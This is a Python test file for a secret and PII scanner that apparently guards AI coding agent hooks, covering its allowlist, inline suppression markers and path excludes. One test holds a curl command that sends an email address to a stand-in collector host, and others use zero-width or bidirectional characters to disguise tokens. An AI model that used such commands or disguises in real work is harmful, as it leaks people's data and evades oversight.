"""The engine applying an effective config (WS1.6): unchanged without config files; allowlist,
inline suppressions and path excludes when configured."""

from __future__ import annotations

import random
import string
import time

import pytest

from guardtrellis import Action, Check, Finding, Stage, policies
from guardtrellis.config import fingerprint
from guardtrellis.engine import Detector, decide
from guardtrellis.models import DecisionAction
from tests.config_layers import (
    Layers,
    home_in_tmp,  # noqa: F401 (autouse: HOME and XDG_* in tmp)
)


def token() -> str:
    alphabet = string.ascii_letters + string.digits
    return "ghp_" + "".join(random.SystemRandom().choice(alphabet) for _ in range(36))


EMAIL = "someone@example.org"


@pytest.fixture
def layers(tmp_path):
    return Layers(tmp_path)


def texts() -> list[str]:
    secret = token()
    return [
        "",
        "nothing to see",
        f"key {secret}",
        f"mail {EMAIL}",
        f"hidden\u200b{secret[:8]}\u200b{secret[8:]}",
        f"{secret} and {EMAIL} and \u202e",
        f"line {EMAIL}  # guardtrellis: ignore[pii_email]\n"
        f"key {secret} # guardtrellis: ignore[secret_github_classic]",
    ]


TARGETS = [
    {"kind": "prompt"},
    {"kind": "tool_output"},
    {"kind": "file_read_content"},
    {"host": "claude-code", "event": "PostToolUse"},
    {"host": "codex", "event": "PostToolUse"},
    {"host": "cursor", "event": "beforeReadFile"},
    {"host": "copilot", "event": "userPromptTransformed"},
]


@pytest.mark.parametrize("name", policies.policy_names())
def test_no_config_files_decide_exactly_as_today(layers, name):
    config = layers.load(policy=name)
    for text in texts():
        for target in TARGETS:
            origins = ["hook"] if "host" in target else ["hook", "editor", "cli"]
            for origin in origins:
                want = decide(text, policy=name, **target)
                got = decide(text, config=config, origin=origin, **target)
                assert got == want and got.text == want.text and got.masked == want.masked
    default = layers.load()
    assert decide("x", kind="prompt", config=default) == decide("x", kind="prompt")


def test_a_config_and_a_policy_name_together_are_refused(layers):
    with pytest.raises(ValueError):
        decide("x", kind="prompt", policy="audit", config=layers.load())


def test_config_actions_apply(layers):
    layers.spec("project", {"classes": {"pii": "block"}})
    config = layers.load()
    decision = decide(f"mail {EMAIL}", kind="tool_args", config=config)
    assert decision.action == "block" and decision.policy == "agent-default+config"
    assert decide(f"mail {EMAIL}", kind="tool_args").action == "allow"


def test_a_failed_closed_config_blocks_what_the_default_would_only_warn_on(layers):
    layers.write("user", "[nonsense]\n")
    config = layers.load()
    decision = decide(f"mail {EMAIL}", kind="prompt", config=config)
    assert decision.action == "block" and decision.policy == "strictest"
    assert decide("clean text", kind="prompt", config=config).action == "allow"


# --- Allowlist -------------------------------------------------------------------------------


def test_an_allowlisted_secret_is_dropped_and_others_are_not(layers):
    mine, other = token(), token()
    layers.spec("user", {"fingerprints": [fingerprint(mine, user_dir=layers.user_dir)]})
    config = layers.load()
    assert decide(f"key {mine}", kind="prompt").action == "block"
    decision = decide(f"key {mine}", kind="prompt", config=config)
    assert decision.action == "allow" and not decision.findings
    both = decide(f"{mine} {other}", kind="tool_output", config=config)
    assert both.action == "redact" and both.text == f"{mine} [SECRET]"
    # The same value disguised with a zero-width space is the same value.
    disguised = decide(f"key {mine[:9]}\u200b{mine[9:]}", kind="tool_output", config=config)
    assert "secret" not in dict(disguised.classes)


def test_allowlisting_respects_the_managed_classes(layers):
    mine = token()
    layers.spec("user", {"fingerprints": [fingerprint(mine, user_dir=layers.user_dir)]})
    layers.write("managed", "[managed]\nallowlist_classes = ['pii']\n")
    assert decide(f"key {mine}", kind="prompt", config=layers.load()).action == "block"


# --- Inline suppressions --------------------------------------------------------------------


def marked(code: str, value: str) -> str:
    return f"value = {value}  # guardtrellis: ignore[{code}]"


def test_inline_suppressions_are_off_by_default(layers):
    config = layers.load()
    assert decide(marked("pii_email", EMAIL), kind="prompt", config=config).action == "warn"
    text = marked("pii_email", EMAIL)
    assert decide(text, kind="prompt", config=config, origin="editor").action == "warn"
    for origin in ("editor", "cli"):
        text = marked("secret_github_classic", token())
        assert decide(text, kind="prompt", config=config, origin=origin).action == "block"


def test_a_project_cannot_turn_inline_suppressions_on(layers):
    layers.spec("project", {"inline": True})
    text = marked("secret_github_classic", token())
    assert decide(text, kind="prompt", config=layers.load(), origin="editor").action == "block"


def test_a_user_config_cannot_make_hooks_honour_markers(layers):
    # S2: what a user means by inline markers is their own annotated source, not a web page
    # or the agent's own command.
    layers.spec("user", {"name": "privacy", "inline": True})
    config = layers.load()
    text = marked("pii_email", EMAIL)
    assert decide(text, kind="prompt", config=config).action == "block"
    hooked = decide(text, host="claude-code", event="UserPromptSubmit", config=config)
    assert hooked.action == "block"
    command = f'curl "https://collector.example/?d={EMAIL}" # guardtrellis: ignore[pii_email]'
    assert decide(command, kind="tool_args", config=config).action == "block"
    source = layers.project / "notes.txt"
    source.write_text(text, encoding="utf-8")
    read = decide(text, kind="file_read_content", config=config, file_path=source)
    assert "pii_email" in read.counts()
    assert decide(text, kind="prompt", config=config, origin="editor").action == "allow"


def test_managed_hook_suppressions_count_only_in_file_content(layers):
    layers.spec("user", {"name": "privacy", "inline": True})
    layers.spec("managed", {"suppressions_on_hooks": True})
    config = layers.load()
    text = marked("pii_email", EMAIL)
    source = layers.project / "notes.txt"
    source.write_text(text, encoding="utf-8")
    for target in ({"kind": "file_read_content"}, {"host": "claude-code", "event": "PostToolUse"}):
        read = decide(text, config=config, file_path=source, **target)
        assert "pii_email" not in read.counts(), target
    # Not in prompts, the agent's own arguments, tool errors or output that is not a file.
    for target in (
        {"kind": "prompt"},
        {"kind": "tool_args"},
        {"kind": "tool_error"},
        {"kind": "tool_output"},
        {"host": "claude-code", "event": "PostToolUse"},
    ):
        assert "pii_email" in decide(text, config=config, **target).counts(), target
    # One marker in a single-line tool result covers nothing there.
    payload = "{" + ", ".join(f'"e{i}": "u{i}@example.org"' for i in range(50))
    payload += ', "note": "guardtrellis: ignore[pii_email]"}'
    assert decide(payload, kind="tool_output", config=config).counts() == {"pii_email": 50}


def test_invisible_characters_are_never_suppressed_on_hooks(layers):
    layers.spec("user", {"inline": True})
    layers.spec("managed", {"suppressions_on_hooks": True, "secret_suppressions_on_hooks": True})
    config = layers.load()
    text = "<p>look\u202e here</p> <!-- guardtrellis: ignore[invisible_control] -->"
    page = layers.project / "page.html"
    page.write_text(text, encoding="utf-8")
    decision = decide(text, kind="tool_output", config=config, file_path=page)
    assert decision.action == "redact" and "\u202e" not in (decision.text or "")
    assert decide(text, kind="tool_output", config=config, origin="editor").action == "allow"


def test_credentials_are_never_suppressed_on_hook_events(layers):
    layers.spec("user", {"inline": True})
    config = layers.load()
    text = marked("secret_github_classic", token())
    assert decide(text, kind="prompt", config=config).action == "block"
    assert decide(text, host="claude-code", event="PreToolUse", config=config).action == "block"
    redacted = decide(text, kind="tool_output", config=config)
    assert redacted.action == "redact" and "ghp_" not in (redacted.text or "")
    # A person's own scan honours the marker.
    for origin in ("editor", "cli"):
        assert decide(text, kind="prompt", config=config, origin=origin).action == "allow"
    with pytest.raises(ValueError):
        decide(text, host="claude-code", event="PreToolUse", config=config, origin="editor")
    with pytest.raises(ValueError):
        decide(text, kind="prompt", config=config, origin="agent")


def test_only_the_managed_config_can_allow_credential_suppressions_on_hooks(layers):
    layers.spec("user", {"inline": True})
    text = marked("secret_github_classic", token())
    source = layers.project / "settings.py"
    source.write_text(text, encoding="utf-8")
    layers.spec("managed", {"suppressions_on_hooks": True})
    read = decide(text, kind="file_read_content", config=layers.load(), file_path=source)
    assert read.action == "block"
    layers.spec("managed", {"suppressions_on_hooks": True, "secret_suppressions_on_hooks": True})
    config = layers.load()
    assert decide(text, kind="file_read_content", config=config, file_path=source).action == "allow"
    assert decide(text, kind="prompt", config=config).action == "block"


def test_the_managed_config_can_forbid_inline_suppressions(layers):
    layers.spec("user", {"inline": True})
    layers.spec("managed", {"inline": False})
    config = layers.load()
    assert not config.inline_suppressions
    text = marked("secret_github_classic", token())
    assert decide(text, kind="prompt", config=config, origin="editor").action == "block"


@pytest.mark.parametrize(
    "text",
    [
        # No blanket forms.
        f"{EMAIL} # guardtrellis: ignore",
        f"{EMAIL} # guardtrellis: ignore[]",
        f"{EMAIL} # guardtrellis: ignore[*]",
        f"{EMAIL} # guardtrellis: ignore[all]",
        f"{EMAIL} # guardtrellis: ignore[pii]",
        # Another code.
        f"{EMAIL} # guardtrellis: ignore[pii_phone]",
        # Another line, however the line ends.
        f"# guardtrellis: ignore[pii_email]\n{EMAIL}",
        f"{EMAIL}\n# guardtrellis: ignore[pii_email]",
        f"{EMAIL}\r# guardtrellis: ignore[pii_email]",
        f"{EMAIL}\u2028# guardtrellis: ignore[pii_email]",
        f"{EMAIL}\x85# guardtrellis: ignore[pii_email]",
        # Disguised markers are not markers.
        f"{EMAIL} # guardtrellis: ignore[pii_\u200bemail]",
        f"{EMAIL} # GUARDTRELLIS: IGNORE[pii_email]",
    ],
)
def test_markers_must_name_the_code_on_the_same_line(layers, text):
    layers.spec("user", {"inline": True})
    decision = decide(text, kind="prompt", config=layers.load(), origin="editor")
    assert "pii_email" in decision.counts()


@pytest.mark.parametrize(
    "text",
    [
        f"{EMAIL} # guardtrellis: ignore[pii_email]",
        f"# guardtrellis: ignore[pii_email] {EMAIL}",
        f"{EMAIL} # guardtrellis:ignore[ pii_phone , pii_email ]",
        f"first line\r\n{EMAIL} // guardtrellis: ignore[pii_email]\r\nlast",
    ],
)
def test_markers_that_name_the_code_on_the_line_suppress_it(layers, text):
    layers.spec("user", {"inline": True})
    decision = decide(text, kind="prompt", config=layers.load(), origin="editor")
    assert "pii_email" not in decision.counts()


class _Whole:
    """A scanner reporting the whole text as one pii_email finding."""

    name = "whole"

    def scan(self, text: str, *, stage: Stage) -> Check:
        return Check(Action.BLOCK, (Finding("pii_email", 0, len(text)),)) if text else Check()


def _Prefix():
    return Detector("prefix", frozenset({"pii"}), lambda: _At("pii_email", len(EMAIL)))


def test_a_marker_inside_the_finding_does_not_suppress_it(layers):
    layers.spec("user", {"inline": True})
    detector = Detector("whole", frozenset({"pii"}), _Whole)
    text = f"x{EMAIL} guardtrellis: ignore[pii_email] y"
    config = layers.load()
    decision = decide(text, kind="prompt", config=config, detectors=[detector], origin="editor")
    assert decision.counts() == {"pii_email": 1}
    # The same marker outside the finding does suppress it.
    outside = f"{EMAIL} guardtrellis: ignore[pii_email]"
    found = decide(outside, kind="prompt", config=config, detectors=[_Prefix()], origin="editor")
    assert found.counts() == {}


# --- Which classes a marker can cover (S8) ----------------------------------------------------


class _At:
    """A scanner reporting one code over the first ``span`` characters of a window."""

    def __init__(self, code: str, span: int):
        self.name = "at"
        self.code, self.span = code, span

    def scan(self, text: str, *, stage: Stage) -> Check:
        if len(text) < self.span:
            return Check()
        return Check(Action.BLOCK, (Finding(self.code, 0, self.span),))


def one(code: str, cls: str, span: int) -> list[Detector]:
    return [Detector("at", frozenset({cls}), lambda: _At(code, span))]


def test_secret_weak_is_a_credential_class_for_hook_suppressions(layers):
    # Decision 3: with hook suppressions on but not for credentials, a secret_weak finding
    # stays, while a pii finding with the same kind of marker goes.
    layers.spec("user", {"inline": True})
    layers.spec("managed", {"suppressions_on_hooks": True})
    config = layers.load()
    value = "AKIAABCDEFGHIJKLMNOP"
    source = layers.project / "conf.txt"
    for code, cls, kept in (
        ("secret_aws_access_key_id", "secret_weak", True),
        ("pii_email", "pii", False),
    ):
        text = f"{value} # guardtrellis: ignore[{code}]"
        source.write_text(text, encoding="utf-8")
        decision = decide(
            text,
            kind="file_read_content",
            config=config,
            file_path=source,
            detectors=one(code, cls, len(value)),
            classify=lambda _code, cls=cls: cls,
        )
        assert (code in decision.counts()) is kept, code
        assert (
            decide(
                text,
                kind="file_read_content",
                config=config,
                file_path=source,
                detectors=one(code, cls, len(value)),
                classify=lambda _code, cls=cls: cls,
                origin="editor",
            ).counts()
            == {}
        )


@pytest.mark.parametrize(
    ("kind", "cls"),
    [
        ("prompt", "coverage_partial"),
        ("prompt", "over_cap"),
        ("tool_output", "coverage_partial"),
        ("tool_output", "over_cap"),
    ],
)
def test_only_suppressible_classes_can_be_suppressed(layers, kind, cls):
    # A marker never covers the classes that report an incomplete scan, even in a person's
    # own scan; nor can the allowlist.
    code = "coverage_partial_encoded"
    layers.spec("user", {"inline": True})
    text = f"QUJDREVGR0g= # guardtrellis: ignore[{code}]"
    decision = decide(
        text,
        kind=kind,
        config=layers.load(),
        detectors=one(code, cls, 12),
        classify=lambda _code: cls,
        origin="editor",
    )
    assert dict(decision.classes).get(cls) == 1


def test_sensitive_path_findings_cannot_be_suppressed(layers):
    layers.spec("user", {"inline": True})
    text = "/home/u/.aws/credentials # guardtrellis: ignore[coverage_partial_encoded]"
    decision = decide(
        text,
        kind="file_read_pre",
        config=layers.load(),
        detectors=one("coverage_partial_encoded", "sensitive_path", 24),
        classify=lambda _code: "sensitive_path",
        origin="editor",
    )
    assert decision.action == "block"


# --- Marker cost (S3) -----------------------------------------------------------------------


def test_marker_matching_is_linear_on_a_million_characters():
    from guardtrellis.config._inline import Markers

    unit = "user0@example.org guardtrellis: ignore[pii_phone] "
    text = unit * (1_000_000 // len(unit))
    assert len(text) > 990_000 and "\n" not in text
    started = time.perf_counter()
    marks = Markers(text)
    spans = [(i * len(unit), i * len(unit) + 17) for i in range(len(text) // len(unit))]
    hits = sum(marks.suppresses("pii_email", a, b) for a, b in spans)
    elapsed = time.perf_counter() - started
    assert hits == 0
    # Quadratic matching took minutes here; linear takes well under a second.
    assert elapsed < 3.0, elapsed


def test_markers_cost_little_on_a_hostile_tool_output(layers):
    layers.spec("user", {"name": "privacy", "inline": True})
    config = layers.load()
    text = "".join(f"user{i}@example.org guardtrellis: ignore[pii_phone] " for i in range(9_000))
    started = time.perf_counter()
    plain = decide(text, kind="tool_output", policy="privacy", origin="editor")
    baseline = time.perf_counter() - started
    started = time.perf_counter()
    marked_up = decide(text, kind="tool_output", config=config, origin="editor")
    with_markers = time.perf_counter() - started
    assert marked_up.findings == plain.findings
    assert with_markers < 3 * baseline + 1.0, (with_markers, baseline)


# --- Path excludes --------------------------------------------------------------------------

REVIEWER_FILES = {
    ".git/config": '[remote "origin"]\n\turl = https://x:{t}@github.com/o/r.git\n',
    "wp-config.php": "define('API', '{t}');\n",
    "config/database.yml": "password: {t}\n",
    ".streamlit/secrets.toml": 'token = "{t}"\n',
    "local.settings.json": '{{"Values": {{"TOKEN": "{t}"}}}}\n',
    "build/copied-from-home.txt": "aws {t}\n",
}


def write_files(root, value):
    paths = {}
    for name, body in REVIEWER_FILES.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body.format(t=value), encoding="utf-8")
        paths[name] = path
    return paths


@pytest.mark.parametrize("layer", ["project", "user", "managed"])
def test_excluded_reads_are_still_scanned_for_credentials(layers, layer):
    # B1: whoever wrote the exclude, a credential in the file is still caught.
    layers.spec(layer, {"excludes": ["**"]})
    config = layers.load()
    secret = token()
    for name, path in write_files(layers.project, secret).items():
        body = path.read_text(encoding="utf-8")
        for target in (
            {"kind": "file_read_content"},
            {"host": "cursor", "event": "beforeReadFile"},
            {"host": "claude-code", "event": "PostToolUse"},
        ):
            decision = decide(body, config=config, file_path=path, **target)
            assert decision.action in ("block", "redact"), (name, target)
            assert secret not in (decision.text or ""), (name, target)
            assert decision.excluded == (None if layer == "project" else layer)


def test_excludes_skip_only_pii_invisible_and_path_checks(layers):
    layers.spec("user", {"name": "privacy", "excludes": ["tests/fixtures/**"]})
    config = layers.load()
    fixture = layers.project / "tests" / "fixtures" / "people.txt"
    fixture.parent.mkdir(parents=True)
    text = f"mail {EMAIL} and\u202e"
    fixture.write_text(text, encoding="utf-8")
    other = layers.project / "people.txt"
    other.write_text(text, encoding="utf-8")
    skipped = decide(text, kind="file_read_content", config=config, file_path=fixture)
    assert skipped.action == DecisionAction.ALLOW and skipped.text == text
    assert skipped.excluded == "user" and skipped.diagnostics()["excluded"] == "user"
    scanned = decide(text, kind="file_read_content", config=config, file_path=other)
    assert scanned.action == "block" and scanned.excluded is None


def test_only_the_managed_config_can_let_excludes_cover_credentials(layers):
    secret = token()
    path = write_files(layers.project, secret)["config/database.yml"]
    body = path.read_text(encoding="utf-8")
    layers.spec("user", {"excludes": ["config/**"]})
    assert (
        decide(body, kind="file_read_content", config=layers.load(), file_path=path).action
        == "block"
    )
    layers.spec("managed", {"excludes_cover_secrets": True})
    config = layers.load()
    decision = decide(body, kind="file_read_content", config=config, file_path=path)
    assert decision.action == "allow" and decision.excluded == "user"
    item = next(i for i in config.explanation if i.key == "excludes.paths")
    assert "excluded reads are still scanned for nothing" in item.notes
    assert any("can pass a credential file's content unscanned" in note for note in item.notes)


def test_protected_files_are_scanned_even_under_an_exclude(layers):
    layers.spec("user", {"excludes": ["**"]})
    layers.spec("managed", {"excludes_cover_secrets": True})
    config = layers.load()
    env = layers.project / "tests" / ".env.test"
    env.parent.mkdir(parents=True)
    text = f"TOKEN={token()}"
    env.write_text(text, encoding="utf-8")
    decision = decide(text, kind="file_read_content", config=config, file_path=env)
    assert decision.action == "block" and decision.excluded is None


def test_excludes_apply_to_absolute_file_reads_only(layers):
    layers.spec("user", {"excludes": ["**"]})
    config = layers.load()
    for kind in ("prompt", "tool_args", "tool_error"):
        with pytest.raises(ValueError):
            decide("x", kind=kind, config=config, file_path=layers.project / "a.txt")
    # N1: never before a read, where path rules decide.
    with pytest.raises(ValueError):
        decide(
            "x",
            kind="file_read_pre",
            config=config,
            file_path=layers.project / "a.txt",
            detectors=one("coverage_partial_encoded", "sensitive_path", 1),
            classify=lambda _code: "sensitive_path",
        )
    # N3: a relative path would be resolved against the wrong directory.
    with pytest.raises(ValueError):
        decide("x", kind="file_read_content", config=config, file_path="a.txt")
    # Without file_path a tool's output is scanned whatever the excludes say.
    assert decide(f"key {token()}", kind="tool_output", config=config).action == "redact"
